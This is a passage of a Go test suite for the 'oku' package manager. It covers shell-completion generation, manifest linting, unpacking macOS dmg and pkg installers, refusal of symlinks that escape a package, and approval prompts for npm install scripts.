			map[string]string{"Tool.app/Contents/MacOS/tool": completer, "Tool.app/Contents/Info.plist": "<plist/>"},
			"bin = [\"Tool.app/Contents/MacOS/tool\"]\napp = [\"Tool.app\"]",
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			m := newMachine(t)
			ref := m.manifest(t, "tool", tc.files,
				tc.artifact+"\ncompletions = { generate = \"tool completions {{shell}}\" }")

			if out, err := m.run(t, "", "add", ref, "--yes"); err != nil {
				t.Fatalf("add: %v\n%s", err, out)
			}

			body, err := os.ReadFile(m.profile("share", "completions", "fish", "tool.fish"))
			if err != nil || string(body) != "complete fish\n" {
				t.Fatalf("fish completions: %v %q", err, body)
			}
		})
	}
}

func TestB215FailedCompletionsCommandFailsTheInstallWithItsOutput(t *testing.T) {
	m := newMachine(t)

	for _, tc := range []struct{ generate, want string }{
		{"tool broken {{shell}}", "no such subcommand: broken"},
		{"true", "printed nothing"},
	} {
		ref := m.manifest(
			t, "tool", map[string]string{"tool": completer},
			"bin = [\"tool\"]\ncompletions = { generate = \""+tc.generate+"\" }",
		)

		_, err := m.run(t, "", "add", ref, "--yes")
		if err == nil || !strings.Contains(err.Error(), tc.want) ||
			!strings.Contains(err.Error(), strings.ReplaceAll(tc.generate, "{{shell}}", "fish")) {
			t.Fatalf("generate = %q: want the command and %q, got %v", tc.generate, tc.want, err)
		}

		if len(m.storeEntries(t)) != 0 {
			t.Fatal("a package whose completions failed entered the store")
		}
	}
}

func TestB216CompletionsDirectoryNamesTheConventionalFiles(t *testing.T) {
	m := newMachine(t)
	ref := m.manifest(
		t, "tool",
		map[string]string{"dir/tool": script, "c/tool.fish": "fish", "c/_tool": "zsh"},
		"bin = [\"dir/tool\"]\ncompletions = \"c/\"",
	)

	out, err := m.run(t, "", "add", ref)
	if err != nil || strings.Contains(out, "[y/N]") {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if !exists(m.profile("share", "completions", "fish", "tool.fish")) ||
		!exists(m.profile("share", "completions", "zsh", "_tool")) ||
		exists(m.profile("share", "completions", "bash")) {
		t.Fatal("want fish and zsh linked and bash skipped")
	}

	none := m.manifest(
		t, "none", map[string]string{"none": script}, "bin = [\"none\"]\ncompletions = \"c/\"",
	)
	if _, err := m.run(t, "", "add", none); err == nil ||
		!strings.Contains(err.Error(), "no none.fish, _none, none.bash or _none.ps1") {
		t.Fatalf("a directory with none of the files was accepted: %v", err)
	}
}

func TestB217InstallStepGeneratesCompletionsFromTheBuiltProgram(t *testing.T) {
	m := newMachine(t)
	source := filepath.Join(m.fixtures, "completer")
	must(t, os.WriteFile(source, []byte(completer), 0o755))

	ref := m.buildManifest(
		t, false, "",
		fmt.Sprintf("[[build.step]]\nrun = \"cp %s tool\"\nshell = \"sh\"\n", source)+
			"[[build.step]]\ninstall = { bin = [\"tool\"], "+
			"completions = { generate = \"tool completions {{shell}}\" } }\n",
	)

	out, err := m.run(t, "", "add", ref)
	if err == nil || !strings.Contains(out, "generates completions") {
		t.Fatalf("want the install step in the approval prompt, got %v\n%s", err, out)
	}

	if out, err := m.run(t, "", "add", ref, "--yes"); err != nil {
		t.Fatalf("add --yes: %v\n%s", err, out)
	}

	body, err := os.ReadFile(m.profile("share", "completions", "zsh", "_tool"))
	if err != nil || string(body) != "complete zsh\n" {
		t.Fatalf("zsh completions: %v %q", err, body)
	}
}

func TestB218LintRejectsCompletionPathsTogetherWithGenerate(t *testing.T) {
	m := newMachine(t)
	path := filepath.Join(m.fixtures, "tool.toml")

	for artifact, want := range map[string]string{
		"completions = { fish = \"c/tool.fish\", generate = \"tool completions {{shell}}\" }": "takes no shell paths",
		"completions = { name = \"tool\", fish = \"c/tool.fish\" }":                           "name goes with generate",
		"completions = { generate = \"tool completions {{sh}}\" }":                            "{{sh}}",
	} {
		must(t, os.WriteFile(path, []byte(
			"[package]\nname = \"tool\"\ndescription = \"a tool\"\n[version]\nvalue = \"1.0.0\"\n"+
				"[[artifact]]\nurl = \"https://example.com/tool.tar.gz\"\nsha256 = \""+
				strings.Repeat("a", 64)+"\"\nbin = [\"tool\"]\n"+artifact+"\n",
		), 0o644))

		out, err := m.run(t, "", "manifest", "lint", path)
		if err == nil || !strings.Contains(out, want) {
			t.Errorf("lint accepted %s, or did not say %q: %v\n%s", artifact, want, err, out)
		}
	}
}

func TestB301ADiskImageThatOnlyCarriesAPackageUnpacksThePackage(t *testing.T) {
	if runtime.GOOS != "darwin" {
		t.Skip("dmg and pkg are unpacked with macOS tools")
	}

	m := newMachine(t)

	payload := filepath.Join(m.fixtures, "payload")
	must(t, os.MkdirAll(filepath.Join(payload, "bin"), 0o755))
	must(t, os.WriteFile(filepath.Join(payload, "bin", "tool"), []byte("#!/bin/sh\necho from package\n"), 0o755))

	image := filepath.Join(m.fixtures, "image")
	must(t, os.MkdirAll(image, 0o755))

	if out, err := exec.Command("/usr/bin/pkgbuild", "--quiet", "--root", payload,
		"--identifier", "test.oku.tool", "--version", "1", "--install-location", "/usr/local/tool",
		filepath.Join(image, "Install Tool.pkg")).CombinedOutput(); err != nil {
		t.Skipf("cannot build an installer package here: %v\n%s", err, out)
	}

	dmg := filepath.Join(m.fixtures, "tool.dmg")
	diskImage(t, image, dmg)

	data, err := os.ReadFile(dmg)
	must(t, err)

	m.installAndRun(t, m.fileManifest(t, "image.dmg", data, `bin = ["Install Tool.pkg/Payload/bin/tool"]`), "from package")

	// Beside an app, a package is an extra, such as an uninstaller, and stays a
	// file.
	must(t, os.MkdirAll(filepath.Join(image, "Tool.app", "Contents", "MacOS"), 0o755))
	must(t, os.WriteFile(filepath.Join(image, "Tool.app", "Contents", "MacOS", "tool"),
		[]byte("#!/bin/sh\necho from app\n"), 0o755))

	withApp := filepath.Join(m.fixtures, "with-app.dmg")
	diskImage(t, image, withApp)

	data, err = os.ReadFile(withApp)
	must(t, err)

	fresh := newMachine(t)
	fresh.installAndRun(t, fresh.fileManifest(t, "with-app.dmg", data,
		"bin = [\"Tool.app/Contents/MacOS/tool\", { name = \"uninstall\", path = \"Install Tool.pkg\" }]"), "from app")
}

func TestB443APackageThatInstallsABundleUnpacksItUnderTheBundlesName(t *testing.T) {
	if runtime.GOOS != "darwin" {
		t.Skip("pkg is unpacked with macOS tools")
	}

	m := newMachine(t)

	// The payload is the inside of the bundle, as Tailscale ships it.
	payload := filepath.Join(m.fixtures, "payload")
	must(t, os.MkdirAll(filepath.Join(payload, "Contents", "MacOS"), 0o755))
	must(t, os.WriteFile(filepath.Join(payload, "Contents", "MacOS", "tool"),
		[]byte("#!/bin/sh\necho from bundle\n"), 0o755))

	flat := filepath.Join(m.fixtures, "flat.pkg")
	if out, err := exec.Command("/usr/bin/pkgbuild", "--quiet", "--root", payload,
		"--identifier", "test.oku.tool", "--version", "1", "--install-location", "/Applications/Tool.app", flat).
		CombinedOutput(); err != nil {
		t.Skipf("cannot build an installer package here: %v\n%s", err, out)
	}

	data, err := os.ReadFile(flat)
	must(t, err)

	m.installAndRun(t, m.fileManifest(t, "flat.pkg", data,
		"bin = [\"Payload/Tool.app/Contents/MacOS/tool\"]"), "from bundle")

	distribution := filepath.Join(m.fixtures, "distribution.pkg")
	if out, err := exec.Command("/usr/bin/productbuild", "--quiet", "--package", flat, distribution).
		CombinedOutput(); err != nil {
		t.Skipf("cannot build a distribution package here: %v\n%s", err, out)
	}

	data, err = os.ReadFile(distribution)
	must(t, err)

	fresh := newMachine(t)
	fresh.installAndRun(t, fresh.fileManifest(t, "distribution.pkg", data,
		"bin = [\"flat.pkg/Payload/Tool.app/Contents/MacOS/tool\"]"), "from bundle")
}

func TestB648AnAbsoluteLinkInAnInstallerPackageNamesAFileOfThePackage(t *testing.T) {
	if runtime.GOOS != "darwin" {
		t.Skip("pkg is unpacked with macOS tools")
	}

	for name, c := range map[string]struct{ location, target, refused string }{
		"at the root":            {"/", "/lib/run", ""},
		"under its location":     {"/usr/local", "/usr/local/lib/run", ""},
		"outside its location":   {"/usr/local", "/etc/hosts", "leads outside the package"},
		"beside a like location": {"/usr/local", "/usr/local2/lib/run", "leads outside the package"},
	} {
		t.Run(name, func(t *testing.T) {
			m := newMachine(t)

			payload := filepath.Join(m.fixtures, "payload")
			must(t, os.MkdirAll(filepath.Join(payload, "lib"), 0o755))
			must(t, os.MkdirAll(filepath.Join(payload, "bin"), 0o755))
			must(t, os.WriteFile(filepath.Join(payload, "lib", "run"), []byte("#!/bin/sh\necho from link\n"), 0o755))
			must(t, os.Symlink(c.target, filepath.Join(payload, "bin", "tool")))

			pkg := filepath.Join(m.fixtures, "tool.pkg")
			if out, err := exec.Command("/usr/bin/pkgbuild", "--quiet", "--root", payload,
				"--identifier", "test.oku.tool", "--version", "1", "--install-location", c.location, pkg).
				CombinedOutput(); err != nil {
				t.Fatalf("build the package: %v\n%s", err, out)
			}

			data, err := os.ReadFile(pkg)
			must(t, err)

			file := m.fileManifest(t, "tool.pkg", data, "bin = [\"Payload/bin/tool\"]")
			if c.refused == "" {
				m.installAndRun(t, file, "from link")

				return
			}

			if _, err := m.run(t, "", "add", file, "--yes"); err == nil || !strings.Contains(err.Error(), c.refused) {
				t.Fatalf("want an error with %q, got %v", c.refused, err)
			}
		})
	}
}

func TestB340AnNPMPackageWhoseTreeHasInstallScriptsNamesThemAndAsks(t *testing.T) {
	m := newMachine(t)
	npmServerWith(t, &m, "", true, "1.1.0", "1.2.0")

	must(t, os.MkdirAll(m.config, 0o755))
	must(t, os.WriteFile(
		filepath.Join(m.config, "config.toml"),
		[]byte(fmt.Sprintf("[runtimes]\nnode = %q\n", m.fakeNode(t))), 0o644,
	))

	// 1.1.0 has no install script in its tree, so nothing runs and nobody is asked.
	out, err := m.run(t, "", "add", "npm:@scope/tool@1.1.0", "--yes")
	if err != nil || strings.Contains(out, "install scripts") {
		t.Fatalf("add 1.1.0: %v\n%s", err, out)
	}

	_, err = m.run(t, "", "remove", "tool")
	must(t, err)

	// 1.2.0 pulls in native-dep, which builds when npm installs it. The one
	// approval names it before its script runs, and one build runs it.
	m.opts.Interactive = yes()

	out, err = m.run(t, "y\n", "add", "npm:@scope/tool@1.2.0")
	if err != nil {
		t.Fatalf("add 1.2.0: %v\n%s", err, out)
	}

	if strings.Count(out, "run them?") != 1 || !strings.Contains(out, "runs the install scripts of native-dep") {
		t.Fatalf("add 1.2.0 should ask once, naming native-dep:\n%s", out)
	}

	builds, err := filepath.Glob(filepath.Join(m.data, "store", "tool-1.2.0-*"))
	must(t, err)

	if len(builds) != 1 {
		t.Fatalf("add 1.2.0 left %d builds in the store, want 1: %v", len(builds), builds)
	}

	ran, err := filepath.Glob(filepath.Join(m.data, "store", "*", "lib", "node_modules", "native-dep", "postinstall-ran"))
	must(t, err)

	if len(ran) == 0 {
		t.Fatal("the install script of native-dep did not run")
	}

	locked, err := os.ReadFile(filepath.Join(m.config, "oku.lock"))
	must(t, err)

	if !strings.Contains(string(locked), `scripts = [\"native-dep\"]`) && !strings.Contains(string(locked), `scripts = ["native-dep"]`) {
		t.Fatalf("the translated manifest in oku.lock does not name native-dep:\n%s", locked)
	}
}

func TestB358SyncOfAnNPMPackageInTheStoreRunsNoNPM(t *testing.T) {
	m := newMachine(t)
	npmServerWith(t, &m, "", true, "1.1.0")

	must(t, os.MkdirAll(m.config, 0o755))
	must(t, os.WriteFile(
		filepath.Join(m.config, "config.toml"),
		[]byte(fmt.Sprintf("[runtimes]\nnode = %q\n", m.fakeNode(t))), 0o644,
	))

	out, err := m.run(t, "", "add", "npm:@scope/tool@1.1.0", "--yes")
	if err != nil || !strings.Contains(out, "building") {
		t.Fatalf("add should build the package: %v\n%s", err, out)
	}

	// The build is in the store, so sync neither installs the tree again nor
	// looks for its install scripts.
	out, err = m.run(t, "", "sync", "--yes")
	must(t, err)

	if strings.Contains(out, "building") {
		t.Fatalf("sync built the package again:\n%s", out)
	}
}

func TestB436TwoQuestionsReadTheirOwnAnswers(t *testing.T) {
	// A yes for both shows the first question left the second line alone, and a
	// no for the second shows it does not take the first one's answer.
	for _, tc := range []struct {
		answers string
		want    []string
		ok      bool
	}{
		{"y\ny\n", []string{"approved one", "approved two"}, true},
		{"y\nn\n", []string{"approved one", "rejected two"}, false},
	} {
		m := newMachine(t)
		m.opts.Interactive = yes()

		var refs []string

		for _, name := range []string{"one", "two"} {
			path := filepath.Join(m.fixtures, name+".toml")
			must(t, os.WriteFile(path, []byte(
				"[package]\nname = \""+name+"\"\n[version]\nvalue = \"1.0.0\"\n[build]\n"+
					strings.ReplaceAll(writeTool+installTool, "tool", name),
			), 0o644))

			refs = append(refs, path)
		}

		out, err := m.run(t, tc.answers, append([]string{"add"}, refs...)...)
		if (err == nil) != tc.ok {
			t.Fatalf("answers %q: add returned %v\n%s", tc.answers, err, out)
		}

		for _, line := range tc.want {
			if !strings.Contains(out, line) {
				t.Fatalf("answers %q: want %q:\n%s", tc.answers, line, out)
			}
		}
	}
}

// writable lets the owner write to every directory under path, as oku does
// before it deletes a read-only package of the store.
func writable(path string) error {
	return filepath.WalkDir(path, func(p string, d fs.DirEntry, err error) error {
		if err != nil || !d.IsDir() {
			return nil
		}

		return os.Chmod(p, 0o755)
	})
}

// removeAll deletes path, which may hold read-only packages of the store.
func removeAll(path string) error {
	if err := writable(path); err != nil {
		return err
	}

	return os.RemoveAll(path)
}
